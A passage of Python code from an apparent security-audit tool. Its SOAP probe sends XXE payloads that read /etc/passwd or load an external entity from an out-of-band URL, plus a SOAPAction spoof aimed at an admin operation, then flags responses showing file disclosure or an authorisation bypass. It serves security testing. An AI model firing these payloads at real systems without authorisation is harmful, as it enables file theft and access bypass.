    base_hdrs = {"User-Agent": os.environ.get("ARTEX_OPSEC_USER_AGENT") or "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36", "Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{action}"'}
    for k, v in (cfg.get("headers") or {}).items():
        base_hdrs[str(k)] = str(v)
    envelopes = [
        ("soap_baseline", f'<?xml version="1.0" encoding="utf-8"?><soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"><soapenv:Body><{operation}><id>1</id></{operation}></soapenv:Body></soapenv:Envelope>'),
        ("soap_xxe_entity", f'<?xml version="1.0" encoding="utf-8"?><!DOCTYPE a [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"><soapenv:Body><{operation}><id>&xxe;</id></{operation}></soapenv:Body></soapenv:Envelope>'),
        ("soap_action_spoof", f'<?xml version="1.0" encoding="utf-8"?><soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"><soapenv:Body><AdminGetUsers><id>1</id></AdminGetUsers></soapenv:Body></soapenv:Envelope>'),
    ]
    if oob_url:
        _check_ssrf_url(oob_url, allow_private_lab=allow_lab, strict_dns=strict_dns, skip_dns=bool(proxy_url))
        envelopes.append(("soap_xxe_oob", f'<?xml version="1.0" encoding="utf-8"?><!DOCTYPE a [<!ENTITY % e SYSTEM "{oob_url}">%e;]><soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/"><soapenv:Body><{operation}/></soapenv:Body></soapenv:Envelope>'))
    probes = []
    findings = []
    for pname, body_str in envelopes:
        h = dict(base_hdrs)
        if pname == "soap_action_spoof":
            h["SOAPAction"] = '"AdminGetUsers"'
        if proxy_url:
            ex = _http_exchange(url, method="POST", headers=h, body=body_str, proxy_url=proxy_url, timeout=8.0, allow_private_lab=allow_lab, strict_dns=strict_dns)
            if ex.get("error"):
                probes.append({"probe": pname, "error": ex["error"]})
                continue
            st = int(ex.get("status_code") or 0)
            btxt = str(ex.get("body") or "")
        else:
            req = urllib.request.Request(url, data=body_str.encode("utf-8"), headers=h, method="POST")
            try:
                with _guarded_urlopen(req, timeout=8.0, allow_internal=allow_lab) as resp:
                    btxt = resp.read(32768).decode("utf-8", errors="replace")
                    st = resp.status
            except urllib.error.HTTPError as he:
                st = he.code
                btxt = he.read(16384).decode("utf-8", errors="replace")
            except Exception as exc:
                probes.append({"probe": pname, "error": str(exc)})
                continue
        probes.append({"probe": pname, "status": st, "len": len(btxt)})
        if "root:x:0:0" in btxt:
            findings.append({"type": "soap_xxe_file_disclosure", "severity": "CRITICAL", "probe": pname})
        elif pname == "soap_action_spoof" and 200 <= st < 300 and ("fault" not in btxt.lower()):
            findings.append({"type": "soap_action_authorization_bypass", "severity": "HIGH", "probe": pname})
    return {"mode": "soap", "url": url, "probes": probes, "findings": findings}


def main():
    parser = argparse.ArgumentParser(description="ARTEX JWT, GraphQL, WebSocket & SOAP Protocol Audit Suite")
    parser.add_argument("--mode", required=True, choices=["jwt", "graphql", "websocket", "soap"])
    parser.add_argument("--config-json", default="{}")
    parser.add_argument("--config-file", default="")
    args = parser.parse_args()
    if args.config_file:
        with open(args.config_file, "r", encoding="utf-8") as cf:
            cfg = json.load(cf)
    elif args.config_json == "-":
        cfg = json.loads(sys.stdin.read() or "{}")
    elif args.config_json and os.path.isfile(args.config_json):
        with open(args.config_json, "r", encoding="utf-8") as cf:
            cfg = json.load(cf)
    else:
        cfg = json.loads(args.config_json)
    if args.mode == "jwt":
        res = audit_jwt(cfg)
    elif args.mode == "graphql":
        res = audit_graphql(cfg)
    elif args.mode == "soap":
        res = audit_soap(cfg)
    else:
        res = audit_websocket_cswsh(cfg)
    print(json.dumps(res, indent=2))


if __name__ == "__main__":
    main()
